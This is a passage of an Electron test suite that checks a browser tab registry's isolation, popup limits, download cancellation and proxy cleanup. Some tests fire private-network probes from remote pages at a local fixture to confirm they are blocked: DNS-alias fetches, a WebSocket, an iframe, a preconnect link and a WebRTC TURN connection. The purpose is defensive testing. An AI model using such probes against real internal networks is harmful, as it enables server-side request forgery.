      const afterClose = registry.snapshot().tabs.length
      releaseLoad()
      await new Promise((resolve) => setTimeout(resolve, 100))
      return {
        pendingTabs: whilePending.tabs.map((tab) => tab.tabId),
        pendingActiveTab: whilePending.activeTabId,
        sourceTabId,
        afterClose,
        afterRelease: registry.snapshot().tabs.length,
      }
    })
    assert.deepEqual(result.pendingTabs, [result.sourceTabId])
    assert.equal(result.pendingActiveTab, result.sourceTabId)
    assert.equal(result.afterClose, 0)
    assert.equal(result.afterRelease, 0)
  } finally {
    await application.close()
    await rm(temporary, { recursive: true, force: true })
  }
})

test(
  'replacing a popup source with a local view closes its pending child',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((_request, response) => response.end('<title>Local page</title>'))
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-popup-source-replace-'))
    const application = await launchRegistryProbe(origin, temporary)
    try {
      const result = await application.evaluate(async (electron, url) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const sourceTabId = registry.snapshot().activeTabId!
        const source = registry.target(sourceTabId)
        let childCreated!: () => void
        const created = new Promise<void>((resolve) => {
          childCreated = resolve
        })
        const hold = (_event: Electron.Event, contents: WebContents) => {
          if (contents === source) return
          electron.app.removeListener('web-contents-created', hold)
          Object.defineProperty(contents, 'loadURL', {
            value: () =>
              new Promise<void>(() => {
                childCreated()
              }),
          })
        }
        electron.app.on('web-contents-created', hold)
        await source.executeJavaScript("window.open('https://example.org/popup'); null")
        await created
        await registry.dispatch({ kind: 'navigate', tabId: sourceTabId, input: `${url}/local` })
        return {
          tabs: registry.snapshot().tabs.length,
          sourceReplaced: registry.target(sourceTabId) !== source,
        }
      }, origin)
      assert.equal(result.sourceReplaced, true)
      assert.equal(result.tabs, 1)
    } finally {
      await application.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'replacing a popup view retains its admission until the tab closes',
  { timeout: 30_000 },
  async () => {
    const fixture = createServer((_request, response) => response.end('<title>Local page</title>'))
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-popup-slot-replace-'))
    const application = await launchRegistryProbe(origin, temporary)
    try {
      const result = await application.evaluate(async (electron, url) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const sourceTabId = registry.snapshot().activeTabId!
        const source = registry.target(sourceTabId)
        let firstCreated!: () => void
        const created = new Promise<void>((resolve) => {
          firstCreated = resolve
        })
        const first = (_event: Electron.Event, contents: WebContents) => {
          if (contents === source) return
          electron.app.removeListener('web-contents-created', first)
          Object.defineProperty(contents, 'getURL', { value: () => 'https://example.org/popup' })
          Object.defineProperty(contents, 'loadURL', {
            value: async () => {
              contents.emit('dom-ready')
              firstCreated()
            },
          })
        }
        electron.app.on('web-contents-created', first)
        await source.executeJavaScript("window.open('https://example.org/popup'); null")
        await created
        const popupTabId = registry.snapshot().activeTabId!
        await registry.dispatch({ kind: 'navigate', tabId: popupTabId, input: `${url}/local` })
        let laterCreated = 0
        const hold = (_event: Electron.Event, contents: WebContents) => {
          laterCreated += 1
          Object.defineProperty(contents, 'loadURL', {
            value: () => new Promise<void>(() => undefined),
          })
        }
        electron.app.on('web-contents-created', hold)
        await source.executeJavaScript(
          "for (let attempt = 0; attempt < 16; attempt++) window.open('https://example.org/next'); null"
        )
        await new Promise((resolve) => setTimeout(resolve, 300))
        electron.app.removeListener('web-contents-created', hold)
        const tabs = registry.snapshot().tabs.length
        await registry.dispatch({ kind: 'close', tabId: sourceTabId })
        return {
          laterCreated,
          tabs,
          popupTabId,
          remainingTabs: registry.snapshot().tabs.map((tab) => tab.tabId),
        }
      }, origin)
      assert.equal(result.laterCreated, 7, JSON.stringify(result))
      assert.equal(result.tabs, 2, JSON.stringify(result))
      assert.deepEqual(result.remainingTabs, [result.popupTabId])
    } finally {
      await application.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

test(
  'real Electron registry isolates pages, prevents private requests and destroys owned views',
  { timeout: 120_000 },
  async () => {
    const hits: string[] = []
    let connections = 0
    const fixture = createServer((incoming, response) => {
      hits.push(incoming.url ?? '')
      if (incoming.url === '/redirect') {
        response.writeHead(302, {
          location: `http://localhost:${(fixture.address() as { port: number }).port}/redirect-target`,
        })
        response.end()
        return
      }
      if (incoming.url === '/download')
        response.setHeader('Content-Disposition', 'attachment; filename="blocked.txt"')
      response.setHeader('Content-Type', 'text/html')
      response.end('<title>Local fixture</title><h1>Local fixture</h1>')
    })
    fixture.on('connection', () => {
      connections += 1
    })
    fixture.listen(0, '127.0.0.1')
    await once(fixture, 'listening')
    const address = fixture.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'scholarseed-browser-'))
    let application: Awaited<ReturnType<typeof _electron.launch>> | undefined
    try {
      application = await launchRegistryProbe(origin, temporary, true)
      const result = await application.evaluate(async (_electron) => {
        await (globalThis as unknown as BrowserFixture).ready
        const { registry, browserWindow } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const first = registry.snapshot().activeTabId!
        const page = registry.target(first)
        const preferences = (
          page as WebContents & { getLastWebPreferences(): WebPreferences }
        ).getLastWebPreferences()
        const isolation = {
          distinct: page.session !== browserWindow.webContents.session,
          persistent: page.session.isPersistent(),
          storagePath: page.session.storagePath,
          preload: preferences.preload,
          nodeIntegration: preferences.nodeIntegration,
          contextIsolation: preferences.contextIsolation,
          sandbox: preferences.sandbox,
        }
        await registry.dispatch({ kind: 'open' })
        const second = registry.snapshot().activeTabId!
        await registry.dispatch({ kind: 'select', tabId: first })
        browserWindow.show()
        await registry.dispatch({
          kind: 'bounds',
          tabId: first,
          visible: true,
          x: 20,
          y: 30,
          width: 100,
          height: 90,
        })
        await registry.dispatch({
          kind: 'bounds',
          tabId: second,
          visible: true,
          x: 20,
          y: 30,
          width: 100,
          height: 90,
        })
        const firstView = browserWindow.contentView.children.find(
          (view) => (view as WebContentsView).webContents.id === page.id
        )!
        const secondView = browserWindow.contentView.children.find(
          (view) => (view as WebContentsView).webContents.id === registry.target(second).id
        )!
        const shown = {
          first: firstView.getVisible(),
          second: secondView.getVisible(),
          bounds: firstView.getBounds(),
        }
        browserWindow.hide()
        await registry.dispatch({
          kind: 'bounds',
          tabId: first,
          visible: true,
          x: 20,
          y: 30,
          width: 100,
          height: 90,
        })
        const hidden = {
          first: firstView.getVisible(),
          second: secondView.getVisible(),
          bounds: firstView.getBounds(),
        }
        browserWindow.show()
        await registry.dispatch({
          kind: 'bounds',
          tabId: first,
          visible: true,
          x: 20,
          y: 30,
          width: 100,
          height: 90,
        })
        const restored = firstView.getVisible()
        await registry.dispatch({ kind: 'select', tabId: second })
        const switched = { first: firstView.getVisible(), second: secondView.getVisible() }
        await registry.dispatch({ kind: 'select', tabId: first })
        const selected = registry.snapshot().activeTabId
        await registry.dispatch({ kind: 'close', tabId: second })
        let deniedMain = false
        try {
          registry.target(String(browserWindow.webContents.id))
        } catch {
          deniedMain = true
        }
        return {
          first,
          second,
          isolation,
          selected,
          deniedMain,
          pageId: page.id,
          count: registry.snapshot().tabs.length,
          shown,
          hidden,
          restored,
          switched,
        }
      })
      assert.notEqual(result.first, result.second)
      assert.equal(result.selected, result.first)
      assert.equal(result.count, 1)
      assert.equal(result.deniedMain, true)
      assert.deepEqual(result.shown, {
        first: true,
        second: false,
        bounds: { x: 20, y: 30, width: 100, height: 90 },
      })
      assert.deepEqual(result.hidden, {
        first: false,
        second: false,
        bounds: { x: 0, y: 0, width: 0, height: 0 },
      })
      assert.equal(result.restored, true)
      assert.deepEqual(result.switched, { first: false, second: true })
      assert.ok(
        result.isolation.storagePath?.startsWith(join(temporary, 'sessionData', 'Partitions'))
      )
      assert.deepEqual(
        { ...result.isolation, storagePath: undefined },
        {
          distinct: true,
          persistent: true,
          storagePath: undefined,
          preload: undefined,
          nodeIntegration: false,
          contextIsolation: true,
          sandbox: true,
        }
      )
      assert.equal(
        await application.evaluate(async (_electron, url) => {
          const { registry } = globalThis as unknown as BrowserFixture
          await registry.dispatch({
            kind: 'navigate',
            tabId: registry.snapshot().activeTabId!,
            input: url,
          })
          return registry.target(registry.snapshot().activeTabId!).getTitle()
        }, origin),
        'Local fixture'
      )
      const localIsolation = await application.evaluate(async (electron) => {
        const { registry } = globalThis as unknown as BrowserFixture
        const page = registry.target(registry.snapshot().activeTabId!)
        let escaped = false
        try {
          await registry.navigate(registry.snapshot().activeTabId!, 'https://example.com/')
        } catch {
          escaped = true
        }
        return {
          pageId: page.id,
          persistent: page.session.isPersistent(),
          escaped,
          distinctFromDefault: page.session !== electron.session.defaultSession,
        }
      })
      assert.notEqual(localIsolation.pageId, result.pageId)
      assert.equal(localIsolation.persistent, false)
      assert.equal(localIsolation.distinctFromDefault, true)
      assert.equal(localIsolation.escaped, true)
      const transition = await application.evaluate(async (_electron, url) => {
        const { registry } = globalThis as unknown as BrowserFixture
        const previousLocalTabId = registry.snapshot().activeTabId!
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        const remotePage = registry.attach(tabId)
        const detached: string[] = []
        const unsubscribe = registry.onDebuggerDetach((target) => detached.push(target))
        await registry.dispatch({ kind: 'navigate', tabId, input: url })
        const localPage = registry.target(tabId)
        const outcome = {
          stableTab: registry.snapshot().activeTabId === tabId,
          remoteDestroyed: remotePage.isDestroyed(),
          detached: detached.includes(tabId),
          persistent: localPage.session.isPersistent(),
        }
        unsubscribe()
        await registry.dispatch({ kind: 'close', tabId: previousLocalTabId })
        return outcome
      }, origin)
      assert.deepEqual(transition, {
        stableTab: true,
        remoteDestroyed: true,
        detached: true,
        persistent: false,
      })
      assert.equal(
        await application.evaluate(async () => {
          const { registry } = globalThis as unknown as BrowserFixture
          return registry
            .target(registry.snapshot().activeTabId!)
            .executeJavaScript('Notification.requestPermission()')
        }),
        'denied'
      )
      const download = (await application.evaluate(async (_electron, url) => {
        const { registry } = globalThis as unknown as BrowserFixture
        const page = registry.target(registry.snapshot().activeTabId!)
        const cancelled = new Promise((resolve) =>
          page.session.once('will-download', (event, item) => {
            const options = item.getSaveDialogOptions()
            event.preventDefault()
            resolve({
              defaultPath: options.defaultPath,
              askEveryTime: registry.downloadSettings().askEveryTime,
            })
          })
        )
        page.downloadURL(url + '/download')
        return cancelled
      }, origin)) as { defaultPath: string; askEveryTime: boolean }
      assert.equal(download.askEveryTime, true)
      assert.equal(download.defaultPath.endsWith(join('Downloads', 'blocked.txt')), true)
      assert.equal(
        await application.evaluate(async (_electron, url) => {
          const { registry } = globalThis as unknown as BrowserFixture
          try {
            await registry.dispatch({
              kind: 'navigate',
              tabId: registry.snapshot().activeTabId!,
              input: url + '/redirect',
            })
          } catch {
            return true
          }
          return false
        }, origin),
        true
      )
      assert.equal(hits.includes('/redirect-target'), false)
      const allowedHits = hits.length
      const denied = await application.evaluate(async (_electron, url) => {
        const { registry } = globalThis as unknown as BrowserFixture
        await registry.dispatch({ kind: 'open' })
        const tabId = registry.snapshot().activeTabId!
        let blocked = false
        try {
          await registry.navigate(tabId, url)
        } catch {
          blocked = true
        }
        return blocked
      }, origin)
      assert.equal(denied, true)
      assert.equal(hits.length, allowedHits)
      await application.evaluate(async (_electron, url) => {
        const { registry } = globalThis as unknown as BrowserFixture
        const page = registry.target(registry.snapshot().activeTabId!)
        await page.executeJavaScript(`fetch(${JSON.stringify(url + '/blocked')}).catch(() => null)`)
        await page.executeJavaScript(
          `fetch(${JSON.stringify(url.replace('127.0.0.1', 'private-alias.example') + '/dns')}).catch(() => null)`
        )
      }, origin)
      assert.equal(hits.length, allowedHits)
      const connectionCount = connections
      const remoteResult = await application.evaluate(async (_electron, url) => {
        const { registry } = globalThis as unknown as BrowserFixture
        const tabId = registry.snapshot().activeTabId!
        const page = registry.target(tabId)
        const remoteSession = page.session.isPersistent()
        const outcomes = await page.executeJavaScript(`Promise.all([
        fetch(${JSON.stringify(url + '/remote-fetch')}).then(() => false, () => true),
        fetch(${JSON.stringify(url.replace('http:', 'https:').replace('127.0.0.1', 'private-alias.example') + '/remote-dns')}).then(() => false, () => true),
        new Promise(resolve => { const socket = new WebSocket(${JSON.stringify(url.replace('http:', 'ws:') + '/remote-ws')}); socket.onerror = () => resolve(true); socket.onopen = () => { socket.close(); resolve(false) } })
      ])`)
        await page.executeJavaScript(`window.open(${JSON.stringify(url + '/remote-popup')}); null`)
        await page.executeJavaScript(
          `new Promise(resolve => { const frame = document.createElement('iframe'); frame.src = ${JSON.stringify(url + '/remote-frame')}; frame.onload = () => resolve(null); frame.onerror = () => resolve(null); document.body.append(frame) })`
        )
        return { remoteSession, outcomes, count: registry.snapshot().tabs.length }
      }, origin)
      assert.equal(remoteResult.remoteSession, true)
      assert.deepEqual(remoteResult.outcomes, [true, true, true])
      assert.equal(remoteResult.count, 2)
      assert.equal(hits.length, allowedHits)
      assert.equal(connections, connectionCount)
      await application.evaluate(async (_electron, url) => {
        const { registry } = globalThis as unknown as BrowserFixture
        const localTab = registry.snapshot().tabs.find((tab) => tab.url.startsWith(url))!
        const localPage = registry.target(localTab.tabId)
        await registry.setApiBase(url.replace('http:', 'https:'))
        if (
          !localPage.isDestroyed() ||
          registry.snapshot().tabs.some((tab) => tab.tabId === localTab.tabId)
        )
          throw new Error('local authorization was not revoked')
        const page = registry.target(registry.snapshot().activeTabId!)
        await page.executeJavaScript(`new Promise(resolve => {
        const link = document.createElement('link'); link.rel = 'preconnect'; link.href = ${JSON.stringify(url.replace('http:', 'https:'))}; document.head.append(link);
        const peer = new RTCPeerConnection({ iceServers: [{ urls: ${JSON.stringify('turn:127.0.0.1:' + new URL(url).port + '?transport=tcp')}, username: 'probe', credential: 'probe' }] });
        peer.createDataChannel('probe'); peer.createOffer().then(offer => peer.setLocalDescription(offer));
        setTimeout(() => { peer.close(); resolve(null) }, 2000)
      })`)
      }, origin)
      assert.equal(
        connections,
        connectionCount,
        'remote preconnect / WebRTC must not establish private TCP connections'
      )
      const cleanup = await application.evaluate(async () => {
        const { registry, browserWindow } = globalThis as unknown as BrowserFixture
        const pages = registry.snapshot().tabs.map((tab) => registry.target(tab.tabId))
        await registry.setApiBase('http://127.0.0.1:1')
        browserWindow.destroy()
        await registry.dispose()
        return {
          destroyed: pages.every((page) => page.isDestroyed()),
          count: registry.snapshot().tabs.length,
        }
      })
      assert.deepEqual(cleanup, { destroyed: true, count: 0 })
    } finally {
      await application?.close()
      fixture.closeAllConnections()
      await new Promise<void>((resolve) => fixture.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)

for (const fault of ['initialization', 'cleanup', 'pending', 'revoked'] as const) {
  test(
    `a local Session ${fault} failure does not leave its proxy listener open`,
    { timeout: 15_000 },
    async () => {
      const fixture = createServer((_incoming, response) => response.end('fixture'))
      fixture.listen(0, '127.0.0.1')
      await once(fixture, 'listening')
      const address = fixture.address()
      assert.ok(address && typeof address !== 'string')
      const origin = `http://127.0.0.1:${address.port}`
      const temporary = await mkdtemp(join(tmpdir(), 'scholarseed-browser-failure-'))
      let application: Awaited<ReturnType<typeof _electron.launch>> | undefined
      try {
        application = await launchRegistryProbe(origin, temporary)
        const outcome = await application.evaluate(
          async (electron, { mode, url }) => {
            const probe = globalThis as unknown as BrowserFixture
            await probe.ready
            await probe.registry.dispatch({ kind: 'open' })
            let port = 0
            let release: () => void = () => undefined
            let started: () => void = () => undefined
            const waiting = new Promise<void>((resolve) => {
              release = resolve
            })
            const began = new Promise<void>((resolve) => {
              started = resolve
            })
            electron.app.once('session-created', (isolated) => {
              const setProxy = isolated.setProxy.bind(isolated)
              const closeConnections = isolated.closeAllConnections.bind(isolated)
              let calls = 0
              isolated.setProxy = async (configuration) => {
                port = Number(new URL(configuration.proxyRules!).port)
                started()
                if (mode === 'initialization') throw new Error('injected initialization failure')
                if (mode === 'pending' || mode === 'revoked') await waiting
                await setProxy(configuration)
              }
              isolated.closeAllConnections = async () => {
                calls += 1
                if (mode === 'cleanup' && calls > 1) throw new Error('injected cleanup failure')
                await closeConnections()
              }
            })
            let openError = ''
            const opening = probe.registry.dispatch({ kind: 'open', input: url }).catch((error) => {
              openError = String(error)
            })
            let closeError = ''
            if (mode === 'pending' || mode === 'revoked') {
              await began
              const closing =
                mode === 'pending'
                  ? probe.registry.dispose()
                  : probe.registry.setApiBase('http://127.0.0.1:2')
              release()
              await closing.catch((error) => {
                closeError = String(error)
              })
              await opening
            } else {
              await opening
              try {
                await probe.registry.dispose()
              } catch (error) {
                closeError = String(error)
              }
            }
            return { port, openError, closeError, count: probe.registry.snapshot().tabs.length }
          },
          { mode: fault, url: origin }
        )
        assert.ok(outcome.port > 0)
        assert.equal(await portOpen(outcome.port), false)
        if (fault === 'initialization')
          assert.match(outcome.openError, /injected initialization failure/)
        else if (fault === 'cleanup') assert.match(outcome.closeError, /injected cleanup failure/)
        else assert.match(outcome.openError, /target_closed|permission_denied/)
        assert.equal(outcome.count, fault === 'revoked' ? 1 : 0)
      } finally {
        await application?.close()
        fixture.closeAllConnections()
        await new Promise<void>((resolve) => fixture.close(() => resolve()))
        await rm(temporary, { recursive: true, force: true })
      }
    }
  )
}

test(
  'registry disposal cancels and joins a real in-progress browser download',
  { timeout: 30_000 },
  async () => {
    const server = createServer((incoming, response) => {
      if (incoming.url !== '/file') {
        response.end('<title>Downloads</title>')
        return
      }
      response.writeHead(200, {
        'Content-Disposition': 'attachment; filename="pending.bin"',
        'Content-Length': '1048576',
      })
      response.write(Buffer.alloc(1024))
    })
    server.listen(0, '127.0.0.1')
    await once(server, 'listening')
    const address = server.address()
    assert.ok(address && typeof address !== 'string')
    const origin = `http://127.0.0.1:${address.port}`
    const temporary = await mkdtemp(join(tmpdir(), 'browser-download-drain-'))
    let application: Awaited<ReturnType<typeof _electron.launch>> | undefined
    try {
      application = await launchRegistryProbe(origin, temporary)
      const result = await application.evaluate(
        async (_electron, { origin, destination }) => {
          await (globalThis as unknown as BrowserFixture).ready
          const { registry } = globalThis as unknown as BrowserFixture
          await registry.dispatch({ kind: 'open', input: origin })
          const page = registry.target(registry.snapshot().activeTabId!)
          let outcome = ''
          const started = new Promise<void>((resolve) => {
            page.session.once('will-download', (_event, item) => {
              item.setSavePath(destination)
              item.once('done', (_event, state) => {
                outcome = state
              })
              resolve()
            })
          })
          page.downloadURL(origin + '/file')
          await started
          await registry.dispose()
          return outcome
        },
        { origin, destination: join(temporary, 'pending.bin') }
      )
      assert.equal(result, 'cancelled')
    } finally {
      await application?.close()
      server.closeAllConnections()
      await new Promise<void>((resolve) => server.close(() => resolve()))
      await rm(temporary, { recursive: true, force: true })
    }
  }
)
